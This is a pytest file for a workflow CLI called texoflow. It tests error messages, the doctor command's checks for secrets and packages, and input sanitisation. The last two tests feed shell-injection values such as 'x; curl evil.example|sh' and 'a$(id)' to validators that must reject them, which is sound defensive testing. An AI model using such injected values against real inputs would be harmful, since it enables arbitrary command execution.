"""What a person sees after a mistake: the reason, and a next step that works as printed."""

from __future__ import annotations

import errno
import re
import subprocess
import sys
from pathlib import Path

import pytest

from tests.cli.conftest import Texo
from texoflow import Agent, RunError, load
from texoflow.cli import _reader_gone
from texoflow.cli.commands import _argument
from texoflow.errors import SpecError
from texoflow.project import Project, ProviderConfig
from texoflow.security.secrets import allow_host, set_secret


def test_a_failed_run_continues_with_the_printed_command(texo: Texo, workdir: Path) -> None:
    texo("init")
    (workdir / "shaky_tools.py").write_text(
        "from pathlib import Path\n\n\ndef shaky():\n"
        "    if not Path('fixed').exists():\n        raise ValueError('no')\n"
        "    return {'ok': 1}\n",
        encoding="utf-8",
    )
    config = workdir / "texo.toml"
    config.write_text(
        config.read_text(encoding="utf-8") + '\n[tools.shaky]\nfunction = "shaky_tools:shaky"\n',
        encoding="utf-8",
    )
    (workdir / "workflows" / "shaky one.flow.yaml").write_text(
        "version: 1\nname: shaky\nnodes:\n  first: {type: transform, set: {ok: 1}}\n"
        "  second: {type: tool, tool: shaky}\nedges: [[first, second]]\n",
        encoding="utf-8",
    )
    failed = texo("run", "shaky one")
    assert failed.exit_code == 1
    said = re.search(r'texo run "(shaky one)" --resume (\w+)', failed.stderr.replace("\n", " "))
    assert said is not None, failed.stderr
    (workdir / "fixed").touch()
    again = texo("run", said[1], "--resume", said[2])
    assert again.exit_code == 0, again.stderr


def test_a_misspelled_test_name_fails(texo: Texo) -> None:
    texo("init")
    result = texo("test", "helo")
    assert result.exit_code == 1
    assert "no tests for 'helo'" in result.stderr


def test_doctor_refuses_a_folder_that_is_not_there(texo: Texo) -> None:
    result = texo("doctor", "nowhere")
    assert result.exit_code == 1
    assert "There is no folder" in result.stderr


def test_doctor_names_the_secrets_of_workflows(texo: Texo, workdir: Path) -> None:
    texo("init")
    (workdir / "workflows" / "post.flow.yaml").write_text(
        "version: 1\nname: post\npermissions: {network: [api.test], secrets: [crm]}\nnodes:\n"
        "  a: {type: http, method: GET, url: 'https://api.test/', auth: {secret: crm}}\n",
        encoding="utf-8",
    )
    result = texo("doctor")
    assert result.exit_code == 1
    said = " ".join(result.stdout.split())
    assert "secret 'crm' for workflow 'post' is not stored" in said
    assert "Fix: texo secrets set crm --host api.test" in said
    set_secret("crm", "abcdefgh12345678")
    assert texo("doctor").exit_code == 1  # without its host, the run would still be refused
    allow_host("crm", "api.test")
    assert texo("doctor").exit_code == 0


def test_doctor_notes_a_missing_package(texo: Texo, monkeypatch: pytest.MonkeyPatch) -> None:
    texo("init")
    monkeypatch.setattr("texoflow.cli.doctor.find_spec", lambda name: None)
    result = texo("doctor")
    assert result.exit_code == 0
    assert 'pip install "texoflow[openai]"' in result.stdout.replace("\n", " ")


def test_replaying_a_file_that_is_not_there(texo: Texo) -> None:
    texo("init")
    result = texo("run", "hello", "--replay", "nope.json")
    assert result.exit_code == 1
    assert "There is no recording nope.json" in result.stderr


def test_a_section_written_twice_says_what_to_do(tmp_path: Path) -> None:
    (tmp_path / "texo.toml").write_text(
        '[models]\nfast = "a:b"\n[models]\nsmart = "a:c"\n', encoding="utf-8"
    )
    with pytest.raises(SpecError, match="may appear once"):
        Project.load(tmp_path)


def test_a_relative_path_says_where_it_was_looked_up(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.chdir(tmp_path)
    with pytest.raises(SpecError) as caught:
        load("workflows/x.flow.yaml")
    assert tmp_path.as_posix() in str(caught.value)


def test_mistakes_in_python(project_copy: Path) -> None:
    path = next((project_copy / "workflows").glob("*.flow.yaml"))
    with pytest.raises(RunError, match="approve must be a function"):
        load(path, approve=True)  # type: ignore[arg-type]
    with pytest.raises(RunError, match="given by name") as caught:
        load(path).run("hello")  # type: ignore[arg-type]
    assert caught.value.__context__ is None  # no "no running event loop" above the real error


def test_saving_an_agent_keeps_the_comments_of_the_file_it_replaces(tmp_path: Path) -> None:
    path = tmp_path / "agents" / "reviewer.agent.yaml"
    Agent(name="R", description="Checks.", task="Old.", model="fast").save(path)
    path.write_text("# mine\n" + path.read_text(encoding="utf-8"), encoding="utf-8")
    Agent(name="R", description="Checks.", task="New.", model="fast").save(path)
    text = path.read_text(encoding="utf-8")
    assert text.startswith("# mine\n")
    assert "New." in text
    assert "Old." not in text
    with pytest.raises(RunError, match="must start with a letter"):
        Agent(name="R", description="C.", task="T.", model="fast").save(
            tmp_path / "my-agent.agent.yaml"
        )


def test_the_command_also_runs_as_a_module(tmp_path: Path) -> None:
    done = subprocess.run(
        [sys.executable, "-m", "texoflow", "--version"],
        cwd=tmp_path, capture_output=True, text=True, timeout=60, check=True,
    )  # fmt: skip
    assert done.stdout.startswith("texo ")


def test_only_a_closed_pipe_ends_quietly(monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> None:
    assert not _reader_gone(ValueError("x"))
    assert not _reader_gone(OSError(errno.ENOSPC, "full"))
    assert not _reader_gone(OSError(errno.EINVAL, "bad", "a:file"))
    with (tmp_path / "out").open("w", encoding="utf-8") as file:
        monkeypatch.setattr(sys, "stdout", file)
        assert _reader_gone(OSError(errno.EPIPE, "gone"))


def test_a_module_in_the_project_is_not_run_by_lint(tmp_path: Path) -> None:
    (tmp_path / "typer.py").write_text("print('ran')\nraise SystemExit(9)\n", encoding="utf-8")
    done = subprocess.run(
        [sys.executable, "-m", "texoflow", "--version"],
        cwd=tmp_path,
        capture_output=True,
        text=True,
        check=False,
    )
    assert (done.returncode, "ran" in done.stdout) == (0, False), done.stderr


@pytest.mark.parametrize("name", ["a; curl evil.example", "a$(id)", "a`id`", 'a" & b', "-x"])
def test_a_command_to_copy_holds_nothing_a_shell_would_run(name: str) -> None:
    assert _argument(name) == "<name>"
    assert (_argument("my flow"), _argument("flow")) == ('"my flow"', "flow")


@pytest.mark.parametrize("host", ["x; curl evil.example|sh", "a$(id).example.com", "`id`"])
def test_a_provider_address_is_a_plain_host(host: str) -> None:
    with pytest.raises(ValueError, match="plain host name"):
        ProviderConfig(kind="openai_compat", base_url=f"https://{host}", api_key="secret:openai")
